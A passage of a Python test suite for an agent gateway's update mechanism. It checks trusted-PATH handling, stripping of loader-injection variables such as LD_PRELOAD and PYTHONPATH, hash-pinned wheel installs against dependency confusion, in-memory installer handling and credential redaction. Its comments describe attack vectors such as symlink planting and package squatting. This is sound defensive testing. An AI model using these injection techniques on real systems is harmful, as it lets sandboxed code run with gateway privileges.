                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=asyncio.CancelledError()),
            ),
        ):
            with pytest.raises(asyncio.CancelledError):
                await p.apply()

    @pytest.mark.asyncio
    async def test_check_cancel_during_spawn_propagates_cancellation(self) -> None:
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "c"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=asyncio.CancelledError()),
            ),
        ):
            with pytest.raises(asyncio.CancelledError):
                await p.check()


class TestCommandProviderTrustedPath:
    """The child must not resolve the operator's command words through a PATH
    that can lead with an agent-writable directory."""

    def test_trusted_path_env_replaces_path_only(self) -> None:
        with (
            patch.dict(os.environ, {"PATH": "/home/u/.local/bin:/usr/bin", "LANG": "C"}),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
        ):
            env = _trusted_path_env()
        assert env is not None
        assert env["PATH"] == "/usr/bin:/bin"
        # Everything else survives, so a package manager keeps its proxy/locale.
        assert env["LANG"] == "C"

    def test_trusted_path_env_fails_closed_when_unavailable(self) -> None:
        # No trusted PATH to substitute: refuse rather than pass the inherited
        # (agent-influenceable) PATH through to the child.
        with (
            patch.dict(os.environ, {"PATH": "/orig"}),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value=None,
            ),
        ):
            assert _trusted_path_env() is None

    @pytest.mark.asyncio
    async def test_apply_refuses_without_trusted_path(self) -> None:
        spawn = AsyncMock()
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "kiro_crew.platform.update_provider._trusted_path_env",
                return_value=None,
            ),
            patch("asyncio.create_subprocess_exec", spawn),
        ):
            assert await p.apply() is False
        spawn.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_check_refuses_without_trusted_path(self) -> None:
        spawn = AsyncMock()
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "c"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "kiro_crew.platform.update_provider._trusted_path_env",
                return_value=None,
            ),
            patch("asyncio.create_subprocess_exec", spawn),
        ):
            assert (await p.check()).error
        spawn.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_apply_passes_trusted_env(self) -> None:
        proc = MagicMock()
        proc.returncode = 0
        proc.communicate = AsyncMock(return_value=(b"", b""))
        proc.stdout = _stream(b"")
        proc.stderr = _stream(b"")
        proc.wait = AsyncMock(return_value=proc.returncode)
        spawn = AsyncMock(return_value=proc)
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "kiro_crew.platform.update_provider._trusted_path_env",
                return_value={"PATH": "/usr/bin:/bin"},
            ),
            patch("asyncio.create_subprocess_exec", spawn),
        ):
            assert await p.apply() is True
        assert spawn.await_args.kwargs["env"] == {"PATH": "/usr/bin:/bin"}

    @pytest.mark.asyncio
    async def test_check_passes_trusted_env(self) -> None:
        proc = MagicMock()
        proc.returncode = 0
        proc.communicate = AsyncMock(return_value=(b"9.9.9", b""))
        proc.stdout = _stream(b"9.9.9")
        proc.stderr = _stream(b"")
        proc.wait = AsyncMock(return_value=proc.returncode)
        spawn = AsyncMock(return_value=proc)
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "c"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "kiro_crew.platform.update_provider._trusted_path_env",
                return_value={"PATH": "/usr/bin:/bin"},
            ),
            patch("asyncio.create_subprocess_exec", spawn),
        ):
            assert (await p.check()).available is True
        assert spawn.await_args.kwargs["env"] == {"PATH": "/usr/bin:/bin"}


class TestManualEntryPointsHonourPolicy:
    """`POST /api/update` and `kirocrew update` must not run the built-in
    git/CDN mechanism on a host whose policy selects its own updater. An
    authenticated operator clicking Update is who they say they are, not proof
    that this host may update by git."""

    @pytest.mark.asyncio
    async def test_apply_policy_update_returns_none_without_provider(self) -> None:
        from kiro_crew.platform.governance import UpdatePins
        from kiro_crew.platform.update_provider import apply_policy_update

        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(),
        ):
            assert await apply_policy_update() is None

    @pytest.mark.asyncio
    async def test_apply_policy_update_delegates_when_configured(self) -> None:
        from kiro_crew.platform.governance import UpdatePins
        from kiro_crew.platform.update_provider import apply_policy_update

        pins = UpdatePins(check_command="c", apply_command="a")
        with (
            patch("kiro_crew.platform.governance.active_update_pins", return_value=pins),
            patch.object(CommandProvider, "apply", AsyncMock(return_value=True)) as ap,
        ):
            assert await apply_policy_update() is True
        ap.assert_awaited_once()

    @pytest.mark.asyncio
    async def test_provider_failure_is_reported_not_swallowed(self) -> None:
        """False must reach the caller so it can refuse to fall back."""
        from kiro_crew.platform.governance import UpdatePins
        from kiro_crew.platform.update_provider import apply_policy_update

        pins = UpdatePins(apply_command="a")
        with (
            patch("kiro_crew.platform.governance.active_update_pins", return_value=pins),
            patch.object(CommandProvider, "apply", AsyncMock(return_value=False)),
        ):
            assert await apply_policy_update() is False


class TestWheelUpdateCommandPropagatesDownloadFailure:
    """`curl … | sh` reports sh's status, and a shell handed empty input exits 0,
    so a CDN failure looked like a successful update: version unchanged, gateway
    restarted, check still saw an update, unattended path looped."""

    def test_download_status_is_not_swallowed_by_the_pipe(self) -> None:
        """The invariant is that the DOWNLOAD's failure fails the command, not
        that no pipe appears. A bare `curl … | sh` reports only sh's status; a
        pipe fed from an already-checked variable does not, because the fetch
        ran (and could abort) in the command substitution first."""
        from kiro_crew.platform.update_layout import wheel_update_command

        with patch(
            "kiro_crew.platform.update_layout.cdn_bases",
            return_value=("https://f", "https://a"),
        ):
            cmd = wheel_update_command("stable")
        assert "set -e" in cmd
        # curl's status is consumed by an assignment that `set -e` can abort on,
        # so its output is never piped straight into sh.
        assert '_kc_body="$(curl' in cmd
        assert "curl" not in cmd.split("|", 1)[1], "curl must not sit inside the pipeline"

    @_needs_posix_shell
    def test_download_failure_is_non_zero(self, tmp_path, monkeypatch) -> None:
        """Executed for real, but contained: a stub `curl` on a test-local PATH
        stands in for the network, and TMPDIR plus cwd keep `mktemp` and any
        stray write inside the test directory."""
        import subprocess

        from kiro_crew.platform.update_layout import wheel_update_command

        # Stub curl that fails like an unreachable host, so the assertion is
        # about OUR command's exit-status plumbing, not about the network.
        bin_dir = tmp_path / "bin"
        bin_dir.mkdir()
        fake_curl = bin_dir / "curl"
        fake_curl.write_text("#!/bin/sh\nexit 6\n", encoding="utf-8")
        fake_curl.chmod(0o755)

        with patch(
            "kiro_crew.platform.update_layout.cdn_bases",
            return_value=("https://f", "https://cdn.invalid"),
        ):
            cmd = wheel_update_command("stable")
        shell = _shell_exec_args(cmd)
        assert shell is not None

        env = dict(os.environ)
        env["PATH"] = f"{bin_dir}:{env.get('PATH', '')}"
        env["TMPDIR"] = str(tmp_path)
        result = subprocess.run(shell, capture_output=True, cwd=tmp_path, env=env)
        assert result.returncode != 0, "a failed download must fail the command"


class TestNonManagedPipUpgradeCommand:
    """The plain-pip refusal hint must install the channel's signed, hash-pinned
    wheel by direct URL, so pip consults no index for `kirocrew` and a public
    PyPI squat of the name cannot win. When the signed wheel cannot be fetched
    or verified it reports the failure with retry/manual-install guidance — it
    emits NO name-resolving command, because a `--extra-index-url` fallback
    would reopen the dependency-confusion vector the pinned URL closes."""

    _PAYLOAD = {
        "schema": "kirocrew-cli-artifact-manifest-v1",
        "channel": "insider",
        "version": "9.9.9rc1",
        "wheel_url": (
            "https://download.crew.kiro.dev/cli/insider/9.9.9rc1/"
            "kirocrew-9.9.9rc1-py3-none-any.whl"
        ),
        "sha256": "a" * 64,
    }

    def _payload_for(self, channel: str, version: str):
        wheel = (
            f"https://download.crew.kiro.dev/cli/{channel}/{version}/"
            f"kirocrew-{version}-py3-none-any.whl"
        )
        return {
            "schema": "kirocrew-cli-artifact-manifest-v1",
            "channel": channel,
            "version": version,
            "wheel_url": wheel,
            "sha256": "b" * 64,
        }

    def test_hint_pins_the_signed_wheel_url_and_sha_not_the_index(self) -> None:
        """When the signed manifest resolves, the command installs the exact
        pinned wheel by URL+sha256 — no `-U kirocrew`, no `--extra-index-url`,
        so pip never resolves the name across public PyPI."""
        import sys

        from kiro_crew.platform import update_layout

        with (
            patch(
                "kiro_crew.platform.update_layout.cdn_bases",
                return_value=("https://updates.crew.kiro.dev", "https://download.crew.kiro.dev"),
            ),
            patch(
                "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
                return_value=self._payload_for("insider", "9.9.9rc1"),
            ),
        ):
            hint = update_layout.non_managed_pip_upgrade_command("insider")
        assert hint.command is not None
        assert hint.note == ""
        cmd = hint.command
        # Dependency confusion is closed: a direct pinned URL, no name resolution.
        assert (
            '"https://download.crew.kiro.dev/cli/insider/9.9.9rc1/'
            "kirocrew-9.9.9rc1-py3-none-any.whl#sha256=" + "b" * 64 + '"'
        ) in cmd
        assert "--extra-index-url" not in cmd
        assert "-U kirocrew" not in cmd
        # Still keyed to THIS interpreter, not a bare PATH-resolved `pip`.
        assert sys.executable in cmd
        assert "-m pip install" in cmd
        assert not cmd.startswith("pip ")

    def test_hint_does_not_stage_under_the_agent_writable_trust_keystone(
        self, monkeypatch, tmp_path
    ) -> None:
        """RED-THEN-GREEN. The hint's verification workdir must be a
        gateway-private temp dir, NOT `trust/update-staging` — `trust` is
        sandbox read-write (an in-sandbox agent can write it), so staging there
        lets an agent plant a symlink the gateway would follow. Fails the prior
        attempt that staged under `_staging_dir()` (`trust/update-staging`)."""
        from kiro_crew.platform import update_layout, wheel_engine

        # Mark where the trust keystone would be, so we can assert we're NOT in it.
        keystone = tmp_path / "trust" / "update-staging"
        monkeypatch.setattr(wheel_engine, "_staging_dir", lambda: keystone, raising=True)

        seen = {}

        def _capture(*, channel, feed_base, artifact_base, workdir):
            seen["workdir"] = Path(workdir)
            return self._payload_for(channel, "9.9.9rc1")

        with (
            patch(
                "kiro_crew.platform.update_layout.cdn_bases",
                return_value=("https://updates.crew.kiro.dev", "https://download.crew.kiro.dev"),
            ),
            patch(
                "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
                side_effect=_capture,
            ),
        ):
            hint = update_layout.non_managed_pip_upgrade_command("insider")
        assert hint.command is not None
        workdir = seen["workdir"].resolve()
        # The workdir is NOT the agent-writable trust keystone (nor under it).
        assert workdir != keystone.resolve()
        assert (
            keystone.resolve() not in workdir.parents
        ), f"hint staged under the agent-writable trust keystone {workdir}"

    def test_verification_failure_reports_and_emits_no_name_based_command(self) -> None:
        """RED-THEN-GREEN. When the signed manifest cannot be verified, the hint
        carries NO command — just a failure report pointing at the channel's
        artifact directory. The old `--extra-index-url ... -U kirocrew` fallback
        must not reappear: it resolves `kirocrew` across public PyPI, where a
        higher-versioned squat wins. This fires on a plain-pip Windows host with
        no trusted openssl and on any transient CDN outage, so it is not rare."""
        from kiro_crew.platform import update_layout
        from kiro_crew.platform.wheel_engine import WheelUpdateError

        with (
            patch(
                "kiro_crew.platform.update_layout.cdn_bases",
                return_value=("https://updates.crew.kiro.dev", "https://download.crew.kiro.dev"),
            ),
            patch(
                "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
                side_effect=WheelUpdateError("verification failed"),
            ),
        ):
            hint = update_layout.non_managed_pip_upgrade_command("insider")
        # No runnable command is handed over at all.
        assert hint.command is None
        # The report names the channel artifact directory for a manual install.
        assert "https://download.crew.kiro.dev/cli/insider/" in hint.note
        assert "SHA256SUMS" in hint.note
        # The dependency-confusion forms must appear NOWHERE in the report.
        assert "--extra-index-url" not in hint.note
        assert "-U kirocrew" not in hint.note
        assert "/simple/" not in hint.note

    def test_oserror_also_reports_rather_than_falling_back(self) -> None:
        """A missing openssl / network OSError is a verification failure too, so
        it reports rather than emitting the name-based command."""
        from kiro_crew.platform import update_layout

        with (
            patch(
                "kiro_crew.platform.update_layout.cdn_bases",
                return_value=("https://updates.crew.kiro.dev", "https://download.crew.kiro.dev"),
            ),
            patch(
                "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
                side_effect=OSError("no openssl"),
            ),
        ):
            hint = update_layout.non_managed_pip_upgrade_command("stable")
        assert hint.command is None
        assert "--extra-index-url" not in hint.note
        assert "-U kirocrew" not in hint.note

    def test_pinned_hint_follows_the_cdn_override(self, monkeypatch) -> None:
        """A test or alternate CDN upgrades from the same place it installed
        from, so the override flows into the pinned wheel URL too."""
        from kiro_crew.platform import update_layout

        monkeypatch.setenv("KIROCREW_CDN_BASE", "https://cdn.example.invalid")
        payload = {
            "schema": "kirocrew-cli-artifact-manifest-v1",
            "channel": "nightly",
            "version": "9.9.9rc1",
            "wheel_url": (
                "https://cdn.example.invalid/cli/nightly/9.9.9rc1/"
                "kirocrew-9.9.9rc1-py3-none-any.whl"
            ),
            "sha256": "c" * 64,
        }
        with patch(
            "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
            return_value=payload,
        ):
            hint = update_layout.non_managed_pip_upgrade_command("nightly")
        assert hint.command is not None
        assert (
            '"https://cdn.example.invalid/cli/nightly/9.9.9rc1/'
            "kirocrew-9.9.9rc1-py3-none-any.whl#sha256=" + "c" * 64 + '"'
        ) in hint.command
        assert "--extra-index-url" not in hint.command

    def test_failure_report_follows_the_cdn_override(self, monkeypatch) -> None:
        """On verification failure the manual-install guidance points at the
        same CDN the install came from, honouring the override."""
        from kiro_crew.platform import update_layout
        from kiro_crew.platform.wheel_engine import WheelUpdateError

        monkeypatch.setenv("KIROCREW_CDN_BASE", "https://cdn.example.invalid")
        with patch(
            "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
            side_effect=WheelUpdateError("offline"),
        ):
            hint = update_layout.non_managed_pip_upgrade_command("nightly")
        assert hint.command is None
        assert "https://cdn.example.invalid/cli/nightly/" in hint.note

    def test_pair_hint_upgrade_matches_the_command_and_restart_is_second(self) -> None:
        from kiro_crew.platform import update_layout
        from kiro_crew.platform.wheel_engine import WheelUpdateError

        with (
            patch(
                "kiro_crew.platform.update_layout.cdn_bases",
                return_value=("https://updates.crew.kiro.dev", "https://download.crew.kiro.dev"),
            ),
            patch(
                "kiro_crew.platform.wheel_engine.fetch_verified_manifest",
                side_effect=WheelUpdateError("offline"),
            ),
        ):
            upgrade, restart = update_layout.non_managed_pip_update_hint("stable")
            assert upgrade == update_layout.non_managed_pip_upgrade_command("stable")
        assert restart == "kirocrew restart"


class TestTrustedEnvDropsLoaderInjection:
    """Narrowing PATH is not enough: PYTHONPATH plus a planted sitecustomize.py
    runs on every Python start, and LD_PRELOAD/DYLD_* do the same for any
    dynamically linked binary, so an update command that is a Python or shell
    wrapper would execute agent-writable code as the gateway."""

    def test_loader_variables_are_removed(self, monkeypatch) -> None:
        for var in (
            "PYTHONPATH",
            "PYTHONHOME",
            "LD_PRELOAD",
            "DYLD_INSERT_LIBRARIES",
            "BASH_ENV",
            "IFS",
        ):
            monkeypatch.setenv(var, "/tmp/agent-writable")
        monkeypatch.setenv("LANG", "C.UTF-8")
        with patch(
            "kiro_crew.platform.update_provider.trusted_system_path",
            return_value="/usr/bin:/bin",
        ):
            env = _trusted_path_env()
        assert env is not None
        for var in (
            "PYTHONPATH",
            "PYTHONHOME",
            "LD_PRELOAD",
            "DYLD_INSERT_LIBRARIES",
            "BASH_ENV",
            "IFS",
        ):
            assert var not in env, f"{var} must not reach the update command"
        # Benign variables a package manager needs still survive.
        assert env["LANG"] == "C.UTF-8"


class TestSpawnStartupErrorsAreVerdicts:
    """fd or process exhaustion raises an OSError that is not
    FileNotFoundError; a manual update must get an error verdict, not a crash."""

    @pytest.mark.asyncio
    async def test_check_returns_error_on_oserror(self) -> None:
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "c"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=OSError(24, "Too many open files")),
            ),
        ):
            result = await p.check()
        assert result.error and result.available is False

    @pytest.mark.asyncio
    async def test_apply_returns_false_on_oserror(self) -> None:
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=OSError(24, "Too many open files")),
            ),
        ):
            assert await p.apply() is False


class TestOutputIsBounded:
    """`communicate()` buffers a child's whole output in the gateway's memory
    with no bound, so a chatty package manager could exhaust it before the
    timeout fires. We keep a version string and a capped error summary."""

    @pytest.mark.asyncio
    async def test_huge_stdout_is_capped(self) -> None:
        from kiro_crew.platform.update_provider import (
            _MAX_CAPTURED_OUTPUT,
            _read_bounded_output,
        )

        proc = _fake_proc(stdout=b"x" * (_MAX_CAPTURED_OUTPUT * 4))
        out, _err = await _read_bounded_output(proc, timeout=5, want_stdout=True)
        assert len(out) == _MAX_CAPTURED_OUTPUT

    @pytest.mark.asyncio
    async def test_apply_discards_stdout_but_keeps_bounded_stderr(self) -> None:
        from kiro_crew.platform.update_provider import (
            _MAX_CAPTURED_OUTPUT,
            _read_bounded_output,
        )

        proc = _fake_proc(stdout=b"chatter" * 5000, stderr=b"e" * (_MAX_CAPTURED_OUTPUT * 2))
        out, err = await _read_bounded_output(proc, timeout=5, want_stdout=False)
        assert out == b"", "installer chatter nobody reads must not be buffered"
        assert len(err) == _MAX_CAPTURED_OUTPUT

    @pytest.mark.asyncio
    @_needs_posix_shell
    async def test_a_real_flood_does_not_deadlock_or_grow(self) -> None:
        """Executed for real: draining both pipes concurrently is what stops a
        full pipe buffer from wedging the child."""
        from kiro_crew.platform.update_provider import (
            _MAX_CAPTURED_OUTPUT,
            _read_bounded_output,
            _shell_exec_args,
        )

        argv = _shell_exec_args("yes FLOOD | head -c 4194304")
        assert argv is not None
        proc = await asyncio.create_subprocess_exec(
            *argv,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        out, _err = await _read_bounded_output(proc, timeout=60, want_stdout=True)
        assert len(out) == _MAX_CAPTURED_OUTPUT
        assert proc.returncode == 0

    @pytest.mark.asyncio
    async def test_a_child_that_closes_its_stdio_is_still_timed_out(self) -> None:
        """Closing both pipes ends the drain at once; the bound must cover the exit.

        Driven through a task the test bounds itself, so a regression fails by
        name instead of hanging.
        """
        from kiro_crew.platform.update_provider import _read_bounded_output

        proc = _fake_proc()  # EOF on both streams at once

        async def _never_exits() -> int:
            await asyncio.Event().wait()
            return 0

        proc.wait = _never_exits
        task = asyncio.ensure_future(_read_bounded_output(proc, timeout=0.05, want_stdout=False))
        try:
            done, _ = await asyncio.wait({task}, timeout=5.0)
            assert done, "the bound did not cover proc.wait(): the read never returned"
            with pytest.raises(asyncio.TimeoutError):
                task.result()
        finally:
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)


class TestOneApplyRunIsBounded:
    """governance.md promises operators one apply run may take 600 s, its exit included."""

    @pytest.mark.asyncio
    async def test_the_apply_waits_at_most_600_seconds(self) -> None:
        from kiro_crew.platform import update_provider

        bounds = []

        async def _bounded(_proc, *, timeout, want_stdout):
            bounds.append(timeout)
            return b"", b""

        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "true"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=_fake_proc())),
            patch.object(update_provider, "_read_bounded_output", _bounded),
        ):
            assert await CommandProvider(apply_command="true").apply() is True

        assert bounds == [600]


class TestApplyOwnsTheBundleGap:
    """While the policy command runs it can rewrite the install, so it owns a gap."""

    @pytest.mark.asyncio
    async def test_the_command_runs_as_an_owning_update_step(self) -> None:
        from kiro_crew import update_ownership

        seen = []

        async def _spawn(*_a, **_k):
            seen.append(update_ownership.current_owner())
            return _fake_proc(returncode=0)

        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "true"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", _spawn),
        ):
            assert await CommandProvider(apply_command="true").apply() is True

        assert seen == ["the policy apply command"]
        assert update_ownership.current_owner() is None


class TestInstallerNeverLandsOnDisk:
    """The gateway and an agent share a uid, so a 0600 temp file does not keep
    the agent out: staging the installer to `mktemp` let it swap the contents
    between `curl` writing them and `sh` opening them. The body stays in memory
    instead, which removes the window rather than policing it."""

    def test_command_stages_no_file(self) -> None:
        from kiro_crew.platform.update_layout import wheel_update_command

        with patch(
            "kiro_crew.platform.update_layout.cdn_bases",
            return_value=("https://f", "https://cdn.invalid"),
        ):
            cmd = wheel_update_command("stable")
        assert "mktemp" not in cmd, "no writable temp file may hold the installer"
        assert " -o " not in cmd, "curl must not write the installer to a path"
        # stdin form: -s tells sh to read the script from stdin, -- passes the
        # rest to that script. The file form must NOT carry these.
        assert "sh -s --" in cmd

    def test_empty_body_is_rejected(self) -> None:
        """A shell handed empty input exits 0, which is the false success the
        piped form had; the command must test the body before running it."""
        from kiro_crew.platform.update_layout import wheel_update_command

        with patch(
            "kiro_crew.platform.update_layout.cdn_bases",
            return_value=("https://f", "https://cdn.invalid"),
        ):
            cmd = wheel_update_command("stable")
        assert 'test -n "$_kc_body"' in cmd

    @_needs_posix_shell
    def test_download_failure_still_fails_the_command(self, tmp_path) -> None:
        """Executed for real against a stub `curl` that fails: removing the temp
        file must not re-introduce the exit-status swallowing it was added for."""
        import subprocess

        from kiro_crew.platform.update_layout import wheel_update_command
        from kiro_crew.platform.update_provider import _shell_exec_args

        bin_dir = tmp_path / "bin"
        bin_dir.mkdir()
        fake_curl = bin_dir / "curl"
        fake_curl.write_text("#!/bin/sh\nexit 6\n", encoding="utf-8")
        fake_curl.chmod(0o755)

        with patch(
            "kiro_crew.platform.update_layout.cdn_bases",
            return_value=("https://f", "https://cdn.invalid"),
        ):
            cmd = wheel_update_command("stable")
        argv = _shell_exec_args(cmd)
        assert argv is not None

        env = dict(os.environ)
        env["PATH"] = f"{bin_dir}:{env.get('PATH', '')}"
        env["TMPDIR"] = str(tmp_path)
        result = subprocess.run(argv, capture_output=True, cwd=tmp_path, env=env)
        assert result.returncode != 0, "a failed download must fail the command"
        # And nothing was staged on the way.
        assert not list((tmp_path).glob("tmp*"))


class TestPosixOnlyMarkerIsNotForgotten:
    """Three separate rounds of this PR each added a test that EXECUTES a
    generated command, and each passed locally on Linux while failing the Windows
    shard, because `_shell_exec_args` returns None there BY DESIGN. A Linux-only
    local run cannot catch that, so assert the coupling directly.

    The signal is deliberately "builds an argv AND spawns it", not "mentions
    `_shell_exec_args`": tests that only assert on its RETURN VALUE (such as the
    one pinning the Windows refusal) must keep running on Windows, since that is
    where the behaviour they check lives.
    """

    #: This guard's own body names the tokens it searches for, so it would match
    #: itself; its class is skipped by name rather than by weakening the search.
    _SELF_CLASS = "TestPosixOnlyMarkerIsNotForgotten"

    def test_every_command_executing_test_is_marked(self) -> None:
        import pathlib as _pathlib
        import re

        lines = _pathlib.Path(__file__).read_text(encoding="utf-8").splitlines()
        # (line index, name) for every test function, plus the class it sits in.
        current_class = ""
        tests: list[tuple[int, str, str]] = []
        for i, line in enumerate(lines):
            cls = re.match(r"class (\w+)", line)
            if cls:
                current_class = cls.group(1)
                continue
            fn = re.match(r"    (?:async )?def (test_\w+)", line)
            if fn:
                tests.append((i, fn.group(1), current_class))

        offenders = []
        for idx, name, cls in tests:
            if cls == self._SELF_CLASS:
                continue
            # Walk UP from the def to collect its contiguous decorator lines.
            decorators = []
            j = idx - 1
            while (
                j >= 0
                and lines[j].strip().startswith(("@", ")", '"', "'"))
                or (
                    j >= 0
                    and lines[j].strip()
                    and not lines[j].strip().startswith("#")
                    and lines[j].startswith("        ")
                )
            ):
                decorators.append(lines[j])
                j -= 1
                if len(decorators) > 12:
                    break
            decorator_text = "\n".join(decorators)

            # Walk DOWN to the end of this test's body.
            end = len(lines)
            for k in range(idx + 1, len(lines)):
                stripped = lines[k]
                if (
                    stripped.strip()
                    and not stripped.startswith("        ")
                    and not stripped.startswith("    )")
                ):
                    end = k
                    break
            body = "\n".join(lines[idx:end])

            builds = "_shell_exec_args(" in body
            spawns = "subprocess.run(" in body or "create_subprocess_exec(" in body
            if not (builds and spawns):
                continue
            if "_needs_posix_shell" in decorator_text or "skipif" in decorator_text:
                continue
            offenders.append(name)

        assert not offenders, (
            "these tests build an argv with _shell_exec_args (None on Windows by "
            f"design) and spawn it, but lack @_needs_posix_shell: {offenders}"
        )


class TestWhitespaceCommandsAreNotPresence:
    """A whitespace-only command is truthy, so it would pass the presence check
    that SELECTS the provider, and `sh -c "   "` exits 0. That reads as a
    successful update: the gateway restarts, the version has not changed, the
    check still reports an update available, and the unattended path loops.
    Normalising at parse time makes absent and blank the same thing everywhere,
    matching how `source` and `min_version` were already handled."""

    def test_parse_strips_top_level_commands(self) -> None:
        from kiro_crew.platform.governance import UpdatePins

        pins = UpdatePins.from_dict({"apply_command": "   ", "check_command": "\t\n"})
        assert pins.apply_command == ""
        assert pins.check_command == ""

    def test_parse_strips_platform_commands(self) -> None:
        from kiro_crew.platform.governance import UpdatePins

        pins = UpdatePins.from_dict(
            {"platform_commands": {"linux-x86_64": {"apply_command": "  ", "check_command": " \t"}}}
        )
        assert pins.platform_commands["linux-x86_64"] == {
            "apply_command": "",
            "check_command": "",
        }

    def test_a_real_command_keeps_its_text(self) -> None:
        """Stripping must not corrupt a legitimate command."""
        from kiro_crew.platform.governance import UpdatePins

        pins = UpdatePins.from_dict({"apply_command": "  /usr/bin/pkg update  "})
        assert pins.apply_command == "/usr/bin/pkg update"

    def test_whitespace_policy_falls_through_to_legacy(self) -> None:
        """The end-to-end invariant: a blank policy must NOT select a provider,
        because a selected provider owns the update and never falls back."""
        from kiro_crew.platform.governance import UpdatePins

        pins = UpdatePins.from_dict(
            {
                "apply_command": "  ",
                "check_command": "\t",
                "platform_commands": {_current_platform_key(): {"apply_command": "  "}},
            }
        )
        with patch("kiro_crew.platform.governance.active_update_pins", return_value=pins):
            assert resolve_provider() is None


class TestRedactionHappensBeforeTruncation:
    """Slicing stderr to 500 chars BEFORE redacting can cut a credential in half,
    and half a token does not match the redactors' patterns, so the surviving
    fragment reaches gateway.log and /api/logs verbatim. Order, not presence, is
    what makes the redaction effective."""

    @pytest.mark.asyncio
    async def test_a_credential_straddling_the_cap_is_not_leaked(self, caplog) -> None:
        # A credential positioned so the 500-char cap would bisect it.
        secret = _KEY
        # A blank before it: a token glued to a letter is no token.
        padding = "x" * (500 - len(secret) // 2 - 1) + " "
        stderr = (padding + secret + " trailing").encode()

        provider = CommandProvider(check_command="c", apply_command="a")
        proc = _fake_proc(returncode=1, stderr=stderr)
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
            caplog.at_level(logging.ERROR),
        ):
            assert await provider.apply() is False

        logged = "\n".join(r.getMessage() for r in caplog.records)
        assert secret not in logged, "the whole secret must never be logged"
        # The real regression: the FRAGMENT left by a mid-token cut.
        assert secret[: len(secret) // 2] not in logged, (
            "a credential bisected by the 500-char cap leaked its prefix; "
            "redact before truncating"
        )

    def test_both_sites_redact_before_slicing(self) -> None:
        """Pins the ordering in source at both spawn sites, so a future edit that
        reintroduces `decode(...)[:500]` is caught even without a stderr fixture."""
        import inspect

        from kiro_crew.platform import update_provider as provider_mod
        from kiro_crew.slack import gateway as gateway_mod

        for module in (provider_mod, gateway_mod):
            src = inspect.getsource(module)
            assert (
                'decode(errors="replace")[:500]' not in src
            ), f"{module.__name__} truncates before redacting"


class TestCanApply:
    """``can_apply`` must mean "an Update button would actually work here".

    Two halves: an ``apply_command`` is configured, AND :func:`_shell_exec_args`
    can produce an argv for it. The second half is what keeps Windows honest —
    ``_shell_exec_args`` refuses every command there, so a configured
    ``apply_command`` must not render a button whose only possible outcome is
    ``policy_update_failed``.
    """

    def test_false_when_no_apply_command(self):
        assert update_provider.CommandProvider(check_command="check-cmd").can_apply() is False

    def test_true_when_apply_command_is_runnable(self):
        provider = update_provider.CommandProvider(apply_command="apply-cmd")
        with patch.object(
            update_provider, "_shell_exec_args", return_value=["/bin/sh", "-c", "apply-cmd"]
        ):
            assert provider.can_apply() is True

    def test_false_when_no_trusted_shell_can_run_it(self):
